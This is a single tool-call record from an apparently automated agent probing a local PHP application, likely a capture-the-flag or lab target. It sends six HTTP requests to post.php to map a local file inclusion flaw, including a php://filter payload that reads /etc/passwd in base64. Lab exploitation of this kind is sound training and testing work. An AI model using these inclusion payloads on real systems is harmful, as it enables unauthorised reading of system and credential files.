# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_with_php_ext","params":{"max-body-size":500,"query":{"id":"ScriptKiddie.php"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"判断是否自动追加 .php 后缀","tool_name":"do_http_request"},{"identifier":"id_about_root","params":{"max-body-size":500,"query":{"id":"about"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"判断包含基准目录是根目录还是 posts/","tool_name":"do_http_request"},{"identifier":"id_slash_probe","params":{"max-body-size":400,"query":{"id":"foo/bar"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"判断斜杠是否被拦，确认只拦 '..'","tool_name":"do_http_request"},{"identifier":"id_index_root","params":{"max-body-size":400,"query":{"id":"index"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"判断根目录 index.php 是否可被包含","tool_name":"do_http_request"},{"identifier":"id_empty","params":{"max-body-size":400,"query":{"id":""},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"空 id 作为对照基线","tool_name":"do_http_request"},{"identifier":"id_wrapper_abs","params":{"max-body-size":400,"query":{"id":"php://filter/convert.base64-encode/resource=/etc/passwd"},"timeout":10,"url":"http://127.0.0.1:32937/post.php"},"reason":"测试 wrapper 内绝对路径资源","tool_name":"do_http_request"}],"identifier":"probe_join_and_suffix"}
```

